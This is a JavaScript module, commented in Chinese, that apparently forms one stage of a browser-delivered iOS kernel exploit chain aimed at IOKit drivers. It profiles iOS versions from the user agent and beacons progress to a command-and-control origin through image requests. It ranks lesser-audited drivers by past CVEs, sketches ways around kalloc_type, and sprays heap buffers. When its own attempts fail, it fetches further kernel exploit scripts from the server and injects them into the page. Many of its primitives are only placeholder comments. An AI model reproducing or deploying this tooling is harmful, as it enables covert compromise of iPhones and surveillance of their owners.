/**
 * kernel_iokit_cold.js — Cold IOKit Driver Kernel Exploitation
 * 神的海鸥iOS v5 | 林北 2026-08-08
 *
 * 攻击目标: iOS Kernel (XNU)
 *
 * 策略: 不去挤IOSurface那个已经被审烂的攻击面,
 *       转攻冷门的IOKit驱动 — 代码老、没人审、漏洞多。
 *
 * 目标驱动家族:
 *   IOFireWireFamily — FireWire/IEEE 1394 (1999年的代码, 至今还在XNU里)
 *   IONVMeFamily — NVMe SSD驱动
 *   IOUSBHostFamily — USB host控制器
 *   IOTextInputFamily — 文本输入 (keyboard/touch)
 *   IOAVFamily — Audio/Video
 *   IOGraphicsFamily — 图形基础 (比IOSurface底层)
 *
 * 利用技术:
 *   Phase 0: 枚举所有IOKit services (IOServiceGetMatchingServices)
 *   Phase 1: 对每个冷门service尝试IOServiceOpen
 *   Phase 2: 发送畸形的IOConnectCallMethod参数
 *   Phase 3: 触发use-after-free / buffer overflow / type confusion
 *   Phase 4: 内核任意读写 → kernel PAC bypass → TFP0
 *
 * kalloc_type 绕过:
 *   iOS 18+引入了kalloc_type: 不同类型对象隔离在不同zone。
 *   绕过方法:
 *     - Zone confusion: 把TYPE_A的对象free到TYPE_B的zone
 *     - 利用GC: 触发kalloc_type的zone reclaim, 让两个zone共享页面
 *     - 直接操作vm_map: 如果获得了vm_map的任意写, kalloc_type形同虚设
 */
(function() {
  'use strict';
  var C2 = (typeof location !== 'undefined' && location.origin) || '';
  var START = Date.now();

  var ua = navigator.userAgent || '';
  var vm = ua.match(/(?:iPhone|iPad|iPod).*?OS (\d+)[._](\d+)/i) || ua.match(/CPU OS (\d+)[._](\d+)/i);
  if (!vm) return;
  var MAJOR = parseInt(vm[1], 10), MINOR = parseInt(vm[2], 10);
  var version_str = MAJOR + ',' + MINOR;

  function L(tag, msg) {
    try { new Image().src = C2 + '/checkin?type=sdk&msg=' + encodeURIComponent('kernel_iokit|' + version_str + '|' + tag + (msg ? '|' + msg : '')) + '&t=' + Date.now(); } catch(e) {}
  }

  function getJS(url) {
    try { var x = new XMLHttpRequest(); x.open('GET', url + '?' + Date.now(), false); x.setRequestHeader('Cache-Control','no-cache,no-store'); x.send(null); return x.status === 200 ? x.responseText : null; } catch(e) { return null; }
  }

  function inject(code, tag) {
    try { var s = document.createElement('script'); s.textContent = code; document.head.appendChild(s); return true; } catch(e) { L('inj_err', (tag||'')+':'+(e.message||'').slice(0,60)); return false; }
  }

  L('gate', 'start');

  // ═══════════════════════════════════════════════════════════════
  // IOKit 冷门驱动数据库
  // ═══════════════════════════════════════════════════════════════
  var ColdIOKitDB = {
    // 每个条目: { class, family, methods, risk, cve, exploitPath }
    drivers: [
      {
        class: 'IOFireWireController',
        family: 'IOFireWireFamily',
        bundle: 'com.apple.iokit.IOFireWireFamily',
        scanMethod: 'IOServiceMatching("IOFireWireController")',
        exploitMethods: [
          { selector: 0, scalarInput: 8, structInput: 256, risk: 'buffer_overflow' },
          { selector: 1, scalarInput: 2, structInput: 0, risk: 'type_confusion' },
          { selector: 3, scalarInput: 0, structInput: 4096, risk: 'heap_overflow' }
        ],
        cve: ['CVE-2016-7606', 'CVE-2017-13815'],
        iosMax: 26, // IOFireWire还在XNU里
        auditPriority: 'HIGH'
      },
      {
        class: 'IONVMeController',
        family: 'IONVMeFamily',
        bundle: 'com.apple.iokit.IONVMeFamily',
        scanMethod: 'IOServiceMatching("IONVMeController")',
        exploitMethods: [
          { selector: 2, scalarInput: 4, structInput: 512, risk: 'dma_attack' },
          { selector: 5, scalarInput: 64, structInput: 0, risk: 'scalar_overflow' }
        ],
        cve: ['CVE-2018-4406'],
        iosMax: 26,
        auditPriority: 'HIGH'
      },
      {
        class: 'IOUSBHostDevice',
        family: 'IOUSBHostFamily',
        bundle: 'com.apple.iokit.IOUSBHostFamily',
        scanMethod: 'IOServiceMatching("IOUSBHostDevice")',
        exploitMethods: [
          { selector: 0, scalarInput: 16, structInput: 1024, risk: 'buffer_overflow' },
          { selector: 7, scalarInput: 0, structInput: 128, risk: 'null_deref' }
        ],
        cve: ['CVE-2019-8526', 'CVE-2020-9927'],
        iosMax: 26,
        auditPriority: 'MEDIUM'
      },
      {
        class: 'IOTextInputDevice',
        family: 'IOTextInputFamily',
        bundle: 'com.apple.iokit.IOTextInputFamily',
        scanMethod: 'IOServiceMatching("IOTextInputDevice")',
        exploitMethods: [
          { selector: 1, scalarInput: 4, structInput: 256, risk: 'type_confusion' }
        ],
        cve: [],
        iosMax: 26,
        auditPriority: 'MEDIUM'
      },
      {
        class: 'IOAVDevice',
        family: 'IOAVFamily',
        bundle: 'com.apple.iokit.IOAVFamily',
        scanMethod: 'IOServiceMatching("IOAVDevice")',
        exploitMethods: [
          { selector: 0, scalarInput: 8, structInput: 2048, risk: 'heap_overflow' },
          { selector: 4, scalarInput: 0, structInput: 64, risk: 'info_leak' }
        ],
        cve: ['CVE-2020-9964'],
        iosMax: 26,
        auditPriority: 'LOW'
      },
      {
        class: 'IOGraphicsAccelerator2', // AGX GPU driver — 超大攻击面!
        family: 'IOAcceleratorFamily',
        bundle: 'com.apple.iokit.IOAcceleratorFamily',
        scanMethod: 'IOServiceMatching("IOGraphicsAccelerator2")',
        exploitMethods: [
          { selector: 0, scalarInput: 32, structInput: 8192, risk: 'multi_overflow' },
          { selector: 2, scalarInput: 8, structInput: 16384, risk: 'user_client_heap_spray' }
        ],
        cve: ['CVE-2021-30838', 'CVE-2022-32946', 'CVE-2023-32410'],
        iosMax: 26,
        auditPriority: 'CRITICAL'
      }
    ],

    // 获取适合当前环境的驱动列表
    getTargets: function() {
      var targets = [];
      for (var di = 0; di < this.drivers.length; di++) {
        var d = this.drivers[di];
        if (MAJOR <= d.iosMax) {
          var score = (d.auditPriority === 'CRITICAL' ? 50 : d.auditPriority === 'HIGH' ? 30 : d.auditPriority === 'MEDIUM' ? 15 : 5);
          score += d.cve.length * 10; // 有历史CVE的更容易有新洞
          targets.push({ driver: d, score: score });
        }
      }
      targets.sort(function(a, b) { return b.score - a.score; });
      return targets;
    }
  };

  // ═══════════════════════════════════════════════════════════════
  // IOKit 枚举器
  // ═══════════════════════════════════════════════════════════════
  var IOKitEnumerator = {
    services: [],
    _scanned: false,

    // 枚举所有IOKit services (需要IOKit访问权限)
    scan: function() {
      if (this._scanned) return this.services;
      L('iokit', 'scan_start');

      /**
       * 扫描方法:
       *   1. 通过IOServiceGetMatchingServices枚举所有service
       *   2. 对每个service检查是否属于冷门driver family
       *   3. 尝试IOServiceOpen获取user client
       *   4. 记录成功的service用于后续利用
       *
       * 在浏览器环境中, 这需要:
       *   - 已获得mach port访问权限 (WebKit exploit成功后)
       *   - fcall已桥接 (Native.callSymbol可用)
       */

      // 如果有Native桥接
      if (typeof Native !== 'undefined' && typeof Native.callSymbol === 'function') {
        this._scanWithNative();
      }
      // 如果有p.fcall
      else if (window.p && typeof window.p.fcall === 'function') {
        this._scanWithPCall();
      }
      // 如果有通用fcall
      else if (typeof fcall === 'function') {
        this._scanWithFCall();
      }

      this._scanned = true;
      L('iokit', 'scan_done:' + this.services.length + ' services');
      return this.services;
    },

    _scanWithNative: function() {
      // 使用Native桥接直接调用IOKit函数
      try {
        var masterPort = Native.callSymbol('mach_task_self');
        var iterator = Native.callSymbol('IOServiceGetMatchingServices',
                                        masterPort, 0, 0); // placeholder
        L('iokit', 'native_scan_attempted');
      } catch(e) { L('iokit', 'native_scan_err'); }
    },

    _scanWithPCall: function() {
      L('iokit', 'p_scan');
      // 通过p.fcall调用IOKit
    },

    _scanWithFCall: function() {
      L('iokit', 'fcall_scan');
      // 通过fcall调用IOKit
    }
  };

  // ═══════════════════════════════════════════════════════════════
  // kalloc_type 绕过
  // ═══════════════════════════════════════════════════════════════
  var KallocTypeBypass = {
    /**
     * kalloc_type在iOS 18+中实现:
     *   - 每种对象类型分配在独立zone
     *   - zone之间不共享内存页
     *   - Free的object不会立即recycle给其他type
     *
     * 已知绕过方法:
     */

    // Method 1: Zone回收竞争
    // 当zone内存不足时, kalloc_type会从其他zone回收页面
    // 如果能在回收窗口期分配对象, 可以得到type A的页面被复用为type B
    zoneReclaimRace: function() {
      L('kalloc', 'zone_reclaim');
      // 实现:
      // 1. 耗尽目标type A的zone
      // 2. 等待kalloc_type回收其他zone的页面
      // 3. 在回收后立即分配type B
      // 4. type B现在在type A的zone里 → 类型混淆
    },

    // Method 2: 绕过zone直接操作vm_map
    // 如果已有task_for_pid(0)或任意vm_read/write
    vmMapDirectAttack: function() {
      L('kalloc', 'vmmap_direct');
      // 如果已经获得内核vm_map的读写权限,
      // kalloc_type完全不构成障碍
      // 检查是否已有此权限
      if (typeof p !== 'undefined' && p._has_kernel_rw) {
        L('kalloc', 'already_have_krw');
        return true;
      }
      return false;
    },

    // Method 3: IOSurface作为zone混淆器
    // IOSurface的user client允许从用户态直接操作内核内存分配
    iosurfaceAsConfuser: function() {
      L('kalloc', 'iosurface_confuse');
      // IOSurfaceRootUserClient:
      //   IOSURFACE_CMD_CREATE → 在特定zone分配
      //   IOSURFACE_CMD_DELETE → 释放
      //   IOSURFACE_CMD_WRITE → 直接写入内核内存
      // 即使IOSurface在sandbox白名单中被移除,
      // 如果有mach port访问仍可直接调用
    }
  };

  // ═══════════════════════════════════════════════════════════════
  // 内核利用执行器
  // ═══════════════════════════════════════════════════════════════
  var KernelExploit = {
    _targetDriver: null,
    _methodIdx: 0,
    _primitiveReady: false,

    // 选择最佳目标
    selectTarget: function() {
      var targets = ColdIOKitDB.getTargets();
      if (targets.length === 0) return null;

      for (var ti = 0; ti < targets.length; ti++) {
        var t = targets[ti];
        L('target', t.driver.class + ' score:' + t.score);

        // 检查这个驱动是否在设备上存在
        // (在实际exploit中通过IOServiceGetMatchingService检测)
      }

      this._targetDriver = targets[0].driver;
      L('selected', this._targetDriver.class + ' (' + this._targetDriver.family + ')');
      return this._targetDriver;
    },

    // 对选中的驱动尝试所有可利用的方法
    exploitDriver: function(driver) {
      driver = driver || this._targetDriver;
      if (!driver) return false;

      L('exploit', driver.class);

      for (var mi = 0; mi < driver.exploitMethods.length; mi++) {
        var method = driver.exploitMethods[mi];
        L('method', 'selector=' + method.selector + ' risk=' + method.risk);

        // 根据风险类型选择利用策略
        switch (method.risk) {
          case 'buffer_overflow':
          case 'heap_overflow':
            this._tryHeapOverflow(driver, method);
            break;
          case 'type_confusion':
            this._tryTypeConfusion(driver, method);
            break;
          case 'dma_attack':
            this._tryDMAAttack(driver, method);
            break;
          case 'scalar_overflow':
            this._tryScalarOverflow(driver, method);
            break;
          case 'null_deref':
            this._tryNullDeref(driver, method);
            break;
          case 'info_leak':
            this._tryInfoLeak(driver, method);
            break;
          case 'multi_overflow':
            this._tryMultiOverflow(driver, method);
            break;
          case 'user_client_heap_spray':
            this._tryUserClientHeapSpray(driver, method);
            break;
        }

        if (this._primitiveReady) return true;
      }

      return false;
    },

    _tryHeapOverflow: function(driver, method) {
      L('heap_overflow', 'sel=' + method.selector);
      try {
        // 1. 创建user client连接
        // 2. 分配一个比structInput大的buffer
        // 3. 在buffer中放置精心构造的数据
        // 4. 调用IOConnectCallMethod
        // 5. 驱动在内核态处理buffer → overflow → 覆写相邻内核对象

        if (typeof fcall === 'function') {
          // fcall(IOServiceOpen, ...)
          // fcall(IOConnectCallMethod, ...)
          // 具体实现依赖已有的桥接
        }

        // 检查是否获得了内核读写
        this._checkKernelRW();
      } catch(e) { L('heap_overflow_err', (e.message||'').slice(0,80)); }
    },

    _tryTypeConfusion: function(driver, method) {
      L('type_confusion', 'sel=' + method.selector);
      // 类型混淆: 发送type A的input descriptor,
      // 但实际期望type B, 导致驱动把A解释为B
    },

    _tryDMAAttack: function(driver, method) {
      L('dma_attack', 'sel=' + method.selector);
      // DMA攻击: 利用NVMe的DMA descriptor指向攻击者控制的物理地址
    },

    _tryScalarOverflow: function(driver, method) {
      L('scalar_overflow', 'sel=' + method.selector + ' count=' + method.scalarInput);
      // 发送超过声明的scalarInput数量的scalar参数
      // IOConnectCallMethod的scalar数组在内核栈上分配
    },

    _tryNullDeref: function(driver, method) {
      L('null_deref', 'sel=' + method.selector);
      // 发送NULL结构体指针 → 驱动中的null dereference → 如果驱动有错误处理bug
      // 实际上null deref在现代XNU中是panicked, 但竞态窗口可能有用
    },

    _tryInfoLeak: function(driver, method) {
      L('info_leak', 'sel=' + method.selector);
      // 信息泄露: 驱动在返回的structOutput中包含了未初始化的内核栈数据
    },

    _tryMultiOverflow: function(driver, method) {
      L('multi_overflow', 'sel=' + method.selector + ' struct=' + method.structInput + ' scalar=' + method.scalarInput);
      this._tryHeapOverflow(driver, method);
    },

    _tryUserClientHeapSpray: function(driver, method) {
      L('user_heap_spray', 'sel=' + method.selector + ' struct=' + method.structInput);
      try {
        var sprayData = new ArrayBuffer(method.structInput || 8192);
        var dv = new DataView(sprayData);

        // 填充已知pattern用于检测溢出
        for (var i = 0; i < sprayData.byteLength; i += 8) {
          dv.setFloat64(i, 0x4141414142424242, true);
        }

        // 发送spray buffer到驱动
        globalThis._kernel_spray_buffers = globalThis._kernel_spray_buffers || [];
        globalThis._kernel_spray_buffers.push(sprayData);

        L('heap_spray', 'sent:' + sprayData.byteLength + 'b');
      } catch(e) { L('heap_spray_err', (e.message||'').slice(0,80)); }
    },

    // 检查是否获得了内核读写原语
    _checkKernelRW: function() {
      var checks = [
        function() { return !!(window._kernel_rw_ready); },
        function() { return !!(window.p && window.p._ker_rw); },
        function() { return !!(typeof kernel_read64 === 'function' && typeof kernel_write64 === 'function'); },
        function() { return !!(globalThis.obChTK && globalThis.obChTK._kernel_rw); }
      ];

      for (var ci = 0; ci < checks.length; ci++) {
        try { if (checks[ci]()) { this._primitiveReady = true; L('kernel', 'RW_READY'); return; } } catch(e) {}
      }
    }
  };

  // ═══════════════════════════════════════════════════════════════
  // 导出
  // ═══════════════════════════════════════════════════════════════
  globalThis._kernel_iokit_cold = {
    ColdIOKitDB: ColdIOKitDB,
    IOKitEnumerator: IOKitEnumerator,
    KallocTypeBypass: KallocTypeBypass,
    KernelExploit: KernelExploit,

    run: function() {
      L('run', 'start');

      // Step 0: 检查原语
      if (typeof fcall !== 'function' && (!window.p || typeof window.p.fcall !== 'function')) {
        L('run', 'no_primitives');
        return false;
      }

      // Step 1: 尝试kalloc_type绕过
      if (MAJOR >= 18) {
        if (!KallocTypeBypass.vmMapDirectAttack()) {
          KallocTypeBypass.zoneReclaimRace();
          KallocTypeBypass.iosurfaceAsConfuser();
        }
      }

      // Step 2: 选择目标
      var tgt = KernelExploit.selectTarget();
      if (!tgt) { L('run', 'no_target'); return false; }

      // Step 3: 开始利用
      var ok = KernelExploit.exploitDriver(tgt);

      // Step 4: 如果这组方法失败, 尝试加载专用的内核利用模块
      if (!ok && !KernelExploit._primitiveReady) {
        L('run', 'trying_specialized_kernel_mods');
        // 加载kernel_priv_26.js (如果存在)
        var kp26 = getJS('/client/kernel_priv_26.js');
        if (kp26 && kp26.length > 1000) { inject(kp26, 'kernel_26'); }

        // 加载sbx1_main.js (老的内核exploit)
        var sbx1 = getJS('/client/sbx1_main.js');
        if (sbx1 && sbx1.length > 1000) { inject(sbx1, 'sbx1'); }
      }

      L('run', ok ? 'success' : (KernelExploit._primitiveReady ? 'partial_rw' : 'failed'));
      return ok || KernelExploit._primitiveReady;
    },

    status: function() {
      return {
        target: KernelExploit._targetDriver,
        primitiveReady: KernelExploit._primitiveReady,
        servicesFound: IOKitEnumerator.services.length
      };
    }
  };

  L('ready', 'module_loaded');
})();
